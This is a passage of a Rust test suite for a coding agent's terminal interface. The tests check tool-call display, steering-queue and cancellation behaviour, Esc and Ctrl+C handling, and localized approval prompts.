    // A write is exactly what a reader watches, so it keeps its row and the
    // output under it.
    let watched = ToolCallId("call_2".to_string());
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn,
        tool_call_id: watched.clone(),
        tool_name: "write_file".to_string(),
        arguments: json!({ "path": "src/lib.rs" }),
    });
    emit_output(&mut app, &watched, "patching src/lib.rs\n");

    let preview = app.active_turn.as_ref().expect("turn").preview_cells();
    assert!(
        preview.iter().any(|cell| matches!(
            cell,
            HistoryCell::ToolCall {
                tool_name,
                running_for_secs: Some(_),
                ..
            } if tool_name == "write_file"
        )),
        "a watched call keeps its clock: {preview:?}"
    );
    assert!(
        preview.iter().any(|cell| matches!(
            cell,
            HistoryCell::ToolStream { text } if text.contains("patching")
        )),
        "a watched call keeps its output: {preview:?}"
    );
}

/// …but an abandoned turn still shows what was in flight. A call whose outcome
/// never arrived is exactly what a reader needs to see, and the fold policy — a
/// verdict on *finished* calls — has nothing to say about it. This is the
/// invariant that keeps `flushed_cells` separate from `preview_cells`.
#[test]
fn an_abandoned_quiet_call_still_gets_its_row() {
    use deep_code_agent::{ToolCallId, TurnId};
    use serde_json::json;

    let mut app = App::new();
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: TurnId("turn_1".to_string()),
        tool_call_id: ToolCallId("call_1".to_string()),
        tool_name: "read_file".to_string(),
        arguments: json!({ "path": "src/lib.rs" }),
    });

    let preview = app.active_turn.as_ref().expect("turn").preview_cells();
    assert!(preview.is_empty(), "the live preview hides it: {preview:?}");

    let flushed = app.active_turn.as_ref().expect("turn").flushed_cells();
    assert!(
        flushed.iter().any(|cell| matches!(
            cell,
            HistoryCell::ToolCall { tool_name, .. } if tool_name == "read_file"
        )),
        "an interrupted call must not vanish with the turn: {flushed:?}"
    );
}

/// A call that brought diagnostics along must not fold.
///
/// The runtime hands diagnostics to whichever call finishes next, which is not
/// necessarily the edit they describe, so a quiet read can be carrying a type
/// error from an earlier write. Folding that call would reorder the diagnostic
/// around it — or drop it.
#[test]
fn a_call_carrying_a_diagnostic_stays_visible_and_keeps_it() {
    use deep_code_agent::ToolResultStatus::Success;

    let mut app = App::new();
    let turn = deep_code_agent::TurnId("turn_1".to_string());
    // The edit that produced them is itself never foldable.
    finish_tool(&mut app, &turn, "call_1", "write_file", Success);
    // The diagnostics land while the next call is still in flight, and are
    // drained by THAT call's flush.
    app.apply_runtime_event(RuntimeEvent::DiagnosticsUpdated {
        summary: "1 error".to_string(),
        rendered: "src/lib.rs:1:1: error: nope".to_string(),
    });
    finish_tool(&mut app, &turn, "call_2", "read_file", Success);

    assert!(
        app.history.iter().any(|cell| matches!(
            cell,
            HistoryCell::Diagnostics { summary, .. } if summary == "1 error"
        )),
        "the diagnostic must survive: {:?}",
        app.history
    );
    assert!(
        batch_sizes(&app).is_empty(),
        "a call carrying a diagnostic stays visible: {:?}",
        app.history
    );
}

/// A press and a release that straddle a scrollback trim must still fold the
/// block the user pressed on.
///
/// `enforce_history_cap` drains cells from the FRONT, so it moves every history
/// index down by however many it dropped. A `ToolCallFinished` landing between
/// the press and the release can trigger that drain (the cap is checked once per
/// frame), and the stored index then names a different cell — same variant, wrong
/// block. The press records the cap's counter so the release can correct for it.
#[test]
fn a_click_survives_a_trim_between_press_and_release() {
    let mut app = App::new();
    app.history.push(HistoryCell::user("first"));
    app.history.push(HistoryCell::Reasoning {
        text: "thinking".to_string(),
        expanded: false,
    });
    let pressed_on = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(1, FoldTarget::HistoryReasoning(pressed_on))],
        ..snapshot(&["› first", "▸ ✻ 思考 · 1 行"])
    });

    app.mouse_press(1, 1);
    // Exactly what `enforce_history_cap` does when the transcript overflows:
    // drop the oldest cell and count it.
    app.history.remove(0);
    app.trimmed_cells += 1;
    app.mouse_release(1, 1);

    assert!(
        matches!(
            &app.history[pressed_on - 1],
            HistoryCell::Reasoning { expanded, .. } if *expanded
        ),
        "the block the user pressed on must be the one that folds: {:?}",
        app.history
    );
}

/// And when the trim dropped the pressed cell itself, nothing folds — folding a
/// neighbour would be worse than doing nothing, because the user never asked for
/// it.
#[test]
fn a_click_on_a_cell_the_trim_dropped_folds_nothing() {
    let mut app = App::new();
    app.history.push(HistoryCell::user("first"));
    app.history.push(HistoryCell::Reasoning {
        text: "thinking".to_string(),
        expanded: false,
    });
    let pressed_on = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(1, FoldTarget::HistoryReasoning(pressed_on))],
        ..snapshot(&["› first", "▸ ✻ 思考 · 1 行"])
    });

    app.mouse_press(1, 1);
    // The pressed cell is the one that went.
    app.history.remove(pressed_on);
    app.trimmed_cells += 1;
    app.mouse_release(1, 1);

    assert!(
        app.history
            .iter()
            .all(|cell| !matches!(cell, HistoryCell::Reasoning { expanded: true, .. })),
        "nothing may be folded on behalf of a cell that is gone: {:?}",
        app.history
    );
}

/// A press whose transcript is replaced before the release must fold nothing.
///
/// `/clear` and `/resume` swap the transcript wholesale and do not touch the cap
/// counter the release uses to correct for a trim, so a stale `FoldTarget` index
/// names whatever block now sits at that position — same variant, a block the
/// user never pressed on. The guard is `clear_selection` dropping the pending
/// press along with the selection, and it is what those two paths call.
///
/// The replacement here is deliberately hostile — a same-variant cell AT the
/// stale index. Driving the real command instead would not prove the guard:
/// `/clear` leaves a lone welcome cell, the stale index lands past the end, and
/// nothing folds whether the guard is there or not.
#[test]
fn a_press_whose_transcript_is_replaced_folds_nothing_on_release() {
    let mut app = App::new();
    app.history.push(HistoryCell::user("first"));
    app.history.push(HistoryCell::user("second"));
    app.history.push(HistoryCell::Reasoning {
        text: "thinking".to_string(),
        expanded: false,
    });
    // The app already opens with a welcome cell, so this is 3, not 2 — and the
    // replacement below has to be long enough for that index to exist at all,
    // or the guard would go untested (a stale index past the end folds nothing
    // whether the guard is there or not; that false green is what this comment
    // is here to prevent).
    let pressed_on = app.history.len() - 1;
    app.set_transcript_snapshot(TranscriptSnapshot {
        fold_headers: vec![(1, FoldTarget::HistoryReasoning(pressed_on))],
        ..snapshot(&["› first", "› second", "▸ ✻ 思考 · 1 行", "▸ ✻ 思考 · 1 行"])
    });

    app.mouse_press(1, 1);
    // What `/clear` and `/resume` do: a different transcript, index for index —
    // built to the same length from the app's ACTUAL history, because that is
    // what makes the stale index land on a live cell. Guessing the length (or
    // where the welcome cell sits) is how this test passed while broken: an index
    // past the end folds nothing whether the guard is there or not.
    app.history.clear();
    for index in 0..pressed_on {
        app.history
            .push(HistoryCell::user(format!("other {index}")));
    }
    app.history.push(HistoryCell::Reasoning {
        text: "a block the user never pressed on".to_string(),
        expanded: false,
    });
    app.clear_selection();
    app.mouse_release(1, 1);

    assert!(
        app.history
            .iter()
            .all(|cell| !matches!(cell, HistoryCell::Reasoning { expanded: true, .. })),
        "nothing may be folded on behalf of a transcript that is gone: {:?}",
        app.history
    );
}

#[test]
fn arrows_drive_draft_and_history_never_scroll() {
    let mut app = App::new();
    app.remember_prompt("earlier");

    // Single-line draft: ↑ recalls history (stashing the draft), ↓ restores
    // it; the transcript scroll offset never changes.
    for ch in "typing".chars() {
        app.push_char(ch);
    }
    app.on_up();
    assert_eq!(app.scroll_offset, 0, "↑ never scrolls");
    assert_eq!(app.input, "earlier", "single-line ↑ recalls history");
    app.on_down();
    assert_eq!(app.input, "typing", "↓ restores the stashed draft");
    assert_eq!(app.scroll_offset, 0);

    // Multi-line draft: ↑ moves the cursor; at the top line it does nothing
    // (must not clobber the draft with history).
    app.input.clear();
    app.input_cursor = 0;
    for ch in "l1\nl2".chars() {
        app.push_char(ch);
    }
    app.on_up();
    assert_eq!(app.cursor_line_col().0, 0, "↑ moved cursor to first line");
    let at_top = app.input.clone();
    app.on_up();
    assert_eq!(app.input, at_top, "top-line ↑ must not recall history");
    assert_eq!(app.scroll_offset, 0);
}

#[test]
fn ctrl_c_requires_double_press_when_idle() {
    let mut app = App::new();
    app.handle_ctrl_c();
    assert!(!app.should_quit, "first Ctrl+C must not quit");
    assert!(app.quit_armed_by(QuitKey::CtrlC));
    assert!(app.status.contains("再按一次"));
    app.handle_ctrl_c();
    assert!(app.should_quit, "second consecutive Ctrl+C quits");
}

#[test]
fn ctrl_c_clears_input_before_quitting() {
    let mut app = App::new();
    for ch in "draft".chars() {
        app.push_char(ch);
    }
    app.handle_ctrl_c();
    assert!(app.input.is_empty());
    assert!(!app.should_quit);
    assert!(
        !app.quit_armed_by(QuitKey::CtrlC),
        "clearing input does not arm the guard"
    );
}

#[test]
fn ctrl_c_guard_disarmed_by_other_key() {
    let mut app = App::new();
    app.handle_ctrl_c(); // arm
    assert!(app.quit_armed_by(QuitKey::CtrlC));
    app.clear_quit_guard(); // any other key disarms
    app.handle_ctrl_c(); // counts as a fresh first press
    assert!(!app.should_quit);
    assert!(app.quit_armed_by(QuitKey::CtrlC));
}

#[test]
fn ctrl_c_while_streaming_does_not_quit() {
    let mut app = App::new();
    app.is_streaming = true;
    app.handle_ctrl_c();
    assert!(!app.should_quit, "Ctrl+C interrupts the turn, not the app");
}

#[test]
fn streaming_activity_shows_only_while_streaming() {
    let mut app = App::new();
    assert!(
        app.streaming_activity().is_none(),
        "idle shows no indicator"
    );

    app.is_streaming = true;
    app.streaming_since = Some(std::time::Instant::now());
    let (activity, clock) = app.streaming_activity().expect("indicator while streaming");
    assert!(activity.ends_with("生成中"));
    assert!(clock.starts_with(' ') && clock.ends_with('s'), "{clock:?}");

    app.is_streaming = false;
    assert!(app.streaming_activity().is_none());
}

/// While a tool executes, the activity label must name the tool and tick its
/// own clock — "生成中 180s" over a minutes-long `agent` call reads as a hang,
/// which is exactly the report that motivated this.
#[test]
fn streaming_activity_names_the_running_tool() {
    use crate::active_turn::{ActiveToolCell, ActiveTurn, LiveOutput};
    use deep_code_agent::ToolCallId;

    let mut app = App::new();
    app.is_streaming = true;
    app.streaming_since = Some(std::time::Instant::now());

    let mut turn = ActiveTurn::default();
    turn.upsert_tool(ActiveToolCell {
        tool_call_id: ToolCallId("call_1".to_string()),
        tool_name: "agent".to_string(),
        arguments: "{}".to_string(),
        approval: crate::history::ToolApprovalState::NotRequired,
        live_output: LiveOutput::default(),
        started_at: std::time::Instant::now(),
    });
    app.active_turn = Some(turn);

    let (activity, clock) = app.streaming_activity().expect("indicator while running");
    assert!(activity.ends_with("agent 运行中"), "{activity:?}");
    assert!(
        clock
            .strip_prefix(" · ")
            .and_then(|clock| clock.strip_suffix('s'))
            .is_some_and(|seconds| seconds.parse::<u64>().is_ok()),
        "{clock:?}"
    );

    // Tool finished and removed → falls back to the generating label.
    app.active_turn.as_mut().unwrap().tools.clear();
    let (activity, _) = app.streaming_activity().expect("indicator while streaming");
    assert!(activity.contains("生成中"), "{activity:?}");
}

#[test]
fn steering_queues_prompt_while_streaming_without_sending() {
    let mut app = App::new();
    app.is_streaming = true;
    let history_before = app.history.len();

    app.input = "wait, skip the tests".to_string();
    app.submit();

    assert_eq!(app.steering_queue, [UserTurn::new("wait, skip the tests")]);
    assert!(app.input.is_empty(), "composer clears after queueing");
    assert!(app.is_streaming, "queueing must not end the current turn");
    assert_eq!(
        app.history.len(),
        history_before,
        "queued prompt is not shown until the turn finishes (ordering)"
    );
    assert!(app.status.contains("排队"));
}

// `flush_steering_queue` starts a real turn (`tokio::spawn`), so this needs a
// runtime; only the synchronous pre-spawn state is asserted.
#[tokio::test]
async fn steering_flush_sends_combined_queue_after_turn() {
    let mut app = App::new();
    app.is_streaming = true;
    app.input = "first".to_string();
    app.submit();
    app.input = "second".to_string();
    app.submit();
    assert_eq!(app.steering_queue.len(), 2);

    // Turn ends: the queue drains into one combined follow-up, now shown.
    app.is_streaming = false;
    app.flush_steering_queue();

    assert!(app.steering_queue.is_empty(), "queue drains on flush");
    assert!(app.is_streaming, "flush starts the follow-up turn");
    assert!(
        matches!(app.history.last(), Some(HistoryCell::User { text }) if text == "first\n\nsecond"),
        "combined queued prompt is appended after the finished turn"
    );
}

#[test]
fn steering_queue_cleared_on_error() {
    let mut app = App::new();
    app.is_streaming = true;
    app.input = "queued".to_string();
    app.submit();
    assert_eq!(app.steering_queue.len(), 1);

    app.record_error("boom".to_string());
    assert!(
        app.steering_queue.is_empty(),
        "a failed turn drops queued prompts rather than firing them into an error"
    );
    assert!(!app.is_streaming);
}

/// The steering flush starts a new turn, so it must survive the drain loop that
/// triggered it. Previously the trailing `StreamFinished` of the turn that just
/// ended nulled the successor's receiver, leaving that turn running with no UI
/// attached: tools executed and cost accrued invisibly, and an approval request
/// would have parked forever. Drives the real `drain_stream_updates` path.
#[tokio::test]
async fn steering_flush_survives_the_drain_that_triggered_it() {
    let mut app = App::new();
    let (tx, rx) = tokio::sync::mpsc::unbounded_channel();
    app.ui_rx = Some(rx);
    app.is_streaming = true;

    app.input = "and then deploy".to_string();
    app.submit();
    assert_eq!(app.steering_queue.len(), 1);

    // Exactly what the bridge task emits at the end of a turn: the terminal
    // event, then the stream-closed marker, back to back in one drain pass.
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    tx.send(UiUpdate::Event(Box::new(RuntimeEvent::TurnFinished {
        turn_id,
        usage: None,
        telemetry: None,
    })))
    .unwrap();
    tx.send(UiUpdate::StreamFinished).unwrap();

    app.drain_stream_updates();

    assert!(
        app.steering_queue.is_empty(),
        "queue flushed after the turn"
    );
    assert!(app.is_streaming, "the follow-up turn is live");
    assert!(
        app.ui_rx.is_some(),
        "the follow-up turn must keep its receiver — otherwise it runs orphaned"
    );
    assert!(
        matches!(app.history.last(), Some(HistoryCell::User { text }) if text == "and then deploy"),
        "the queued prompt is shown after the finished turn's cells"
    );
}

#[test]
fn steering_queue_dropped_when_stream_closes_without_a_terminal_event() {
    let mut app = App::new();
    app.is_streaming = true;
    app.input = "queued".to_string();
    app.submit();
    assert_eq!(app.steering_queue.len(), 1);

    // Channel closed with no TurnFinished/TurnCancelled/Error: there is no
    // finished turn to attach a follow-up to, so it must not linger and fire at
    // some later, unrelated turn (which would also reorder it).
    app.apply_ui_update(UiUpdate::StreamFinished);

    assert!(app.steering_queue.is_empty());
    assert!(!app.pending_steering_flush);
    assert!(!app.is_streaming);
}

#[test]
fn cancel_clears_the_steering_queue_synchronously() {
    let mut app = App::new();
    app.is_streaming = true;
    app.input = "never mind".to_string();
    app.submit();
    assert_eq!(app.steering_queue.len(), 1);

    // Esc/Ctrl+C means "changed my mind". Waiting for `TurnCancelled` to clear
    // the queue loses the race when the turn already finished: `cancel_turn` is
    // a no-op on an idle runtime, so no `TurnCancelled` ever arrives.
    app.handle_escape();

    assert!(app.steering_queue.is_empty());
    assert!(!app.pending_steering_flush);

    // The cancel lands: nothing queued before Esc may fire. The handler arms a
    // flush (a prompt typed *after* Esc must fire), but it finds the queue
    // empty and stays a no-op — no user cell, no new turn.
    app.apply_runtime_event(RuntimeEvent::TurnCancelled {
        turn_id: deep_code_agent::TurnId("turn_1".to_string()),
    });
    assert!(app.steering_queue.is_empty());
    let cells = app.history.len();
    app.flush_steering_queue();
    assert_eq!(
        app.history.len(),
        cells,
        "the pre-cancel prompt must not fire"
    );
    assert!(!app.is_streaming);
}

/// Esc while `ApprovalRequired` is already in flight. The runtime took the
/// parked batch and finalized the cancellation on the receiver `cancel_turn`
/// returns — which the UI does not pump — so the request that then lands is
/// for a turn that no longer exists. Parking it drew a panel whose every
/// answer the runtime could only drop in silence; the cancel must win, the
/// transcript must say so, and a later turn's prompt must still park.
#[test]
fn approval_arriving_after_cancel_renders_the_cancellation_not_a_panel() {
    let request = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_1".to_string(),
        tool_name: "shell".to_string(),
        description: "shell".to_string(),
        arguments: serde_json::json!({ "command": "mkdir sub" }),
        risk_level: deep_code_agent::RiskLevel::High,
        requires_sandbox: true,
        read_only: false,
        matched_rule: None,
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    };
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "make a dir".to_string(),
    });
    app.is_streaming = true;
    app.handle_escape();
    assert!(app.cancel_requested);

    app.apply_runtime_event(RuntimeEvent::ApprovalRequired {
        turn_id: Some(turn_id.clone()),
        tool_call_id: None,
        request: request.clone(),
    });
    assert!(
        app.pending_approval.is_none(),
        "a cancelled turn's prompt must not be parked"
    );
    assert!(app.is_streaming, "keep observing cancellation tail");
    assert!(app.cancel_requested);
    app.apply_runtime_event(RuntimeEvent::TurnCancelled { turn_id });
    assert!(!app.is_streaming);
    assert!(!app.cancel_requested);
    assert_eq!(app.status, app.tr(TextId::StatusCancelled));
    assert!(
        app.pending_steering_flush,
        "the cancel landed: a prompt typed after Esc fires as after TurnCancelled"
    );

    // Control: the flag does not outlive the cancelled turn — the next turn's
    // request parks exactly as before.
    app.pending_steering_flush = false;
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: deep_code_agent::TurnId("turn_2".to_string()),
        prompt: "again".to_string(),
    });
    app.is_streaming = true;
    app.apply_runtime_event(RuntimeEvent::ApprovalRequired {
        turn_id: Some(deep_code_agent::TurnId("turn_2".to_string())),
        tool_call_id: None,
        request,
    });
    assert!(
        app.pending_approval.is_some(),
        "an uncancelled turn still parks"
    );
}

/// A prompt typed after Esc — while the runtime is still winding the old turn
/// down and `is_streaming` is therefore still set — is the user's replacement
/// request, not a leftover behind the cancelled turn. The cancel itself already
/// emptied the queue synchronously; `TurnCancelled` used to clear it a second
/// time and so swallowed exactly that prompt, right after the composer had
/// confirmed it as queued. It must fire when the cancel lands, as after
/// `TurnFinished`.
#[test]
fn prompt_typed_after_cancel_fires_when_the_cancel_lands() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "first".to_string(),
    });
    app.is_streaming = true;
    app.handle_escape();
    assert!(app.steering_queue.is_empty());
    assert!(
        app.is_streaming,
        "the runtime has not acknowledged the cancel yet"
    );

    app.input = "try this instead".to_string();
    app.submit();
    assert_eq!(app.steering_queue, [UserTurn::new("try this instead")]);

    app.apply_runtime_event(RuntimeEvent::TurnCancelled { turn_id });
    assert!(!app.is_streaming);
    assert_eq!(
        app.steering_queue,
        [UserTurn::new("try this instead")],
        "the cancel landing must not swallow a prompt typed after it"
    );
    assert!(
        app.pending_steering_flush,
        "the queued prompt fires once the drain loop is done, as after TurnFinished"
    );
}

/// A second Esc (or Ctrl+C) while the first cancel is still winding down —
/// status "Cancelling…", `is_streaming` still set — must not drop the prompt
/// queued after the first Esc: that prompt is the replacement request the
/// composer confirmed as queued. Only the *first* cancel means "changed my
/// mind" about what was queued before it.
#[test]
fn a_second_escape_during_cancel_keeps_the_prompt_queued_after_the_first() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "first".to_string(),
    });
    app.is_streaming = true;
    // Control: the first cancel does drop what was queued before it.
    app.steering_queue.push(UserTurn::new("stale follow-up"));
    app.handle_escape();
    assert!(app.steering_queue.is_empty());
    assert!(app.is_streaming, "the cancel has not landed yet");

    app.input = "try this instead".to_string();
    app.submit();
    assert_eq!(app.steering_queue, [UserTurn::new("try this instead")]);

    app.handle_escape();
    assert_eq!(
        app.steering_queue,
        [UserTurn::new("try this instead")],
        "a second Esc during the wind-down must keep the replacement prompt"
    );
    app.handle_ctrl_c();
    assert_eq!(
        app.steering_queue,
        [UserTurn::new("try this instead")],
        "Ctrl+C during the wind-down is the same cancel, same rule"
    );

    app.apply_runtime_event(RuntimeEvent::TurnCancelled { turn_id });
    assert!(!app.is_streaming);
    assert_eq!(app.steering_queue, [UserTurn::new("try this instead")]);
    assert!(app.pending_steering_flush);
}

#[test]
fn steering_queue_is_capped_and_keeps_the_draft() {
    let mut app = App::new();
    app.is_streaming = true;
    for i in 0..STEERING_QUEUE_CAP {
        app.input = format!("msg {i}");
        app.submit();
    }
    assert_eq!(app.steering_queue.len(), STEERING_QUEUE_CAP);

    app.input = "one too many".to_string();
    app.submit();
    assert_eq!(
        app.steering_queue.len(),
        STEERING_QUEUE_CAP,
        "queue stops growing at the cap"
    );
    assert_eq!(
        app.input, "one too many",
        "the refused draft stays in the composer rather than vanishing"
    );
}

#[test]
fn escape_ladder_clears_input_then_arms_then_quits() {
    let mut app = App::new();
    app.input = "draft".to_string();

    app.handle_escape();
    assert!(app.input.is_empty());
    assert!(!app.should_quit);
    assert!(app.status.contains("已清空输入"));

    // Clearing is not a promise to leave: the next press asks.
    app.handle_escape();
    assert!(!app.should_quit);
    app.handle_escape();
    assert!(app.should_quit);
}

#[test]
fn escape_during_streaming_requests_cancel_without_quitting() {
    let mut app = App::new();
    app.is_streaming = true;
    app.input = "keep me".to_string();

    app.handle_escape();

    assert!(!app.should_quit);
    assert_eq!(app.input, "keep me");
    assert!(app.status.contains("取消"));
}

#[tokio::test]
async fn escape_before_the_stream_starts_cancels_the_image_submission() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let mut app = App::new();
    app.runtime = Arc::new(
        AgentRuntime::new(StallingSummaryClient, deep_code_agent::ToolRegistry::new())
            .with_image_workspace(&workspace),
    );
    app.insert_str_at_cursor("review this ");
    assert!(app.attach_image(write_test_png(&workspace, "shot.png")));
    app.submit();
    app.handle_escape();

    // Let the stream finish before the first repaint can dispatch TurnStarted.
    let mut updates = app.ui_rx.take().unwrap();
    let received = tokio::time::timeout(std::time::Duration::from_secs(5), async {
        let mut received = Vec::new();
        while let Some(update) = updates.recv().await {
            received.push(update);
        }
        received
    })
    .await
    .unwrap();
    for update in received {
        app.apply_ui_update(update);
    }

    assert_eq!(app.status, app.tr(TextId::StatusCancelled));
    assert!(!workspace.join(".deep-code/images").exists());
    assert_eq!(app.runtime.unsent_messages().await.len(), 1);
    app.insert_str_at_cursor("continue");
    app.submit();
    wait_for_retry_test_turn(&mut app).await;
    assert!(app.error.is_none());
    assert!(app.runtime.session_messages().await.iter().any(|message| {
        message.role == deep_code_agent::Role::Assistant && message.content.text() == "ok"
    }));
}

#[test]
fn error_event_flushes_partial_assistant_before_error_cell() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "hi".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::AssistantDelta {
        turn_id: turn_id.clone(),
        text: "partial".to_string(),
    });

    app.apply_runtime_event(RuntimeEvent::Error {
        kind: deep_code_agent::RuntimeFailureKind::Execution,
        usage: None,
        turn_id: Some(turn_id),
        message: "boom".to_string(),
    });

    assert!(app.active_turn.is_none(), "active turn flushed on error");
    let assistant_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::Assistant { text } if text == "partial"))
        .expect("partial assistant kept in history");
    let error_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::System { text } if text.contains("boom")))
        .expect("error cell");
    assert!(assistant_index < error_index);
}

#[test]
fn turn_cancelled_event_flushes_active_turn_and_resets_state() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "hang".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::AssistantDelta {
        turn_id: turn_id.clone(),
        text: "partial".to_string(),
    });
    app.is_streaming = true;

    app.apply_runtime_event(RuntimeEvent::TurnCancelled { turn_id });

    assert!(!app.is_streaming);
    assert!(app.status.contains("已取消"));
    assert!(app.active_turn.is_none());
    assert!(app.history.iter().any(|cell| matches!(
        cell,
        HistoryCell::Assistant { text } if text == "partial"
    )));
    assert!(app.history.iter().any(|cell| matches!(
        cell,
        HistoryCell::System { text } if text.contains("已取消")
    )));
}

/// The status line names the tier through its localized label ("High risk" /
/// "高风险"), so the template must not spell "risk" a second time — it once
/// rendered "risk High risk" / "风险 高风险" when both did. Pinned per language
/// because no other test reads this string.
#[test]
fn approval_status_line_spells_the_risk_tier_once() {
    for (lang, expected) in [
        (Lang::En, "Approve 'shell' (High risk, sandbox yes)? y/a/n"),
        (Lang::Zh, "是否批准 'shell'（高风险，沙箱 是）? y/a/n"),
    ] {
        let mut app = App::new();
        app.lang = lang;
        let turn_id = deep_code_agent::TurnId("turn_1".to_string());
        app.apply_runtime_event(RuntimeEvent::TurnStarted {
            turn_id: turn_id.clone(),
            prompt: "run the tests".to_string(),
        });
        app.apply_runtime_event(RuntimeEvent::ApprovalRequired {
            turn_id: Some(turn_id),
            tool_call_id: Some(deep_code_agent::ToolCallId("call_1".to_string())),
            request: deep_code_agent::ApprovalRequest {
                approval_id: deep_code_agent::ApprovalId::new(),
                authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
                network: false,
                call_id: "call_1".to_string(),
                tool_name: "shell".to_string(),
                description: "run cargo test".to_string(),
                arguments: serde_json::json!({ "command": "cargo test" }),
                risk_level: deep_code_agent::RiskLevel::High,
                requires_sandbox: true,
                read_only: false,
                matched_rule: None,
                justification: None,
                resolved_target: None,
                preview: None,
                safety_notes: Vec::new(),
            },
        });
        assert_eq!(app.status, expected, "{lang:?}");
    }
}

/// The runtime's `ApprovalResolved` event names the decision through the same
/// localized labels the y/a/n keypress uses (`ApprovalDecision::text_id`), not
/// the Debug name of the variant — "审批结果: Approved" was English inside a
/// Chinese status line.
#[test]
fn approval_resolved_status_line_is_localized() {
    use deep_code_agent::ApprovalDecision;
    let cases = [
        (
            Lang::En,
            ApprovalDecision::Approved,
            "Approval resolved: approved",
        ),
        (
            Lang::En,
            ApprovalDecision::ApprovedForSession,
            "Approval resolved: approved (session)",
        ),
        (
            Lang::En,
            ApprovalDecision::Denied,
            "Approval resolved: denied",
        ),
        (Lang::Zh, ApprovalDecision::Approved, "审批结果: 已批准"),
        (
            Lang::Zh,
            ApprovalDecision::ApprovedForSession,
            "审批结果: 已批准（本会话）",
        ),
        (Lang::Zh, ApprovalDecision::Denied, "审批结果: 已拒绝"),
    ];
    for (lang, decision, expected) in cases {
        let mut app = App::new();
        app.lang = lang;
        app.apply_runtime_event(RuntimeEvent::ApprovalResolved {
            turn_id: None,
            tool_call_id: deep_code_agent::ToolCallId("call_1".to_string()),
            decision,
        });
        assert_eq!(app.status, expected, "{lang:?} {decision:?}");
    }
}

#[test]
fn approval_events_render_pending_and_resolved_tool_metadata() {
    let mut app = App::new();
    app.scroll_up();
    app.scroll_approval_down();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let tool_call_id = deep_code_agent::ToolCallId("call_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "write something".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn_id.clone(),
        tool_call_id: tool_call_id.clone(),
        tool_name: "write_file".to_string(),
        arguments: serde_json::json!({ "path": "note.txt", "content": "hello" }),
    });
    app.apply_runtime_event(RuntimeEvent::ApprovalRequired {
        turn_id: Some(turn_id.clone()),
        tool_call_id: Some(tool_call_id.clone()),
        request: deep_code_agent::ApprovalRequest {
            approval_id: deep_code_agent::ApprovalId::new(),
            authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
            network: false,
            call_id: "call_1".to_string(),
            tool_name: "write_file".to_string(),
            description: "Write note.txt".to_string(),
            arguments: serde_json::json!({ "path": "note.txt", "content": "hello" }),
            risk_level: deep_code_agent::RiskLevel::High,
            requires_sandbox: true,
            read_only: false,
            matched_rule: Some("write".to_string()),
            justification: None,
            resolved_target: None,
            preview: None,
            safety_notes: Vec::new(),
        },
    });

    // The transcript cell carries only what it renders: the approval badge.
    // Risk tier and sandbox live on the request, shown by the panel below.
    let preview = app.active_turn.as_ref().unwrap().preview_cells();
    assert!(preview.iter().any(|cell| matches!(
        cell,
        HistoryCell::ToolCall { approval, .. }
            if *approval == crate::history::ToolApprovalState::Required
    )));
    // The approval itself is surfaced only by the dedicated panel
    // (app.pending_approval), never as a transcript cell.
    let pending = app.pending_approval.as_ref().expect("pending approval set");
    assert_eq!(pending.matched_rule.as_deref(), Some("write"));
    assert_eq!(format!("{:?}", pending.risk_level), "High");
    assert!(pending.requires_sandbox);
    assert_eq!(app.scroll_offset, 3);
    assert_eq!(app.approval_scroll_offset, 0);

    app.pending_approval = None;
    app.apply_runtime_event(RuntimeEvent::ApprovalResolved {
        turn_id: Some(turn_id.clone()),
        tool_call_id: tool_call_id.clone(),
        decision: deep_code_agent::ApprovalDecision::Approved,
    });
    let result =
        deep_code_agent::ToolResult::success("call_1", "write_file", "{\"bytes_written\":5}");
    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id),
        tool_call_id,
        result,
    });
    assert!(app.history.iter().any(|cell| matches!(
        cell,
        HistoryCell::ToolCall { approval, .. }
            if *approval == crate::history::ToolApprovalState::Approved
    )));
}

#[test]
fn diagnostics_are_flushed_after_tool_call_before_result() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let tool_call_id = deep_code_agent::ToolCallId("call_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "edit file".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
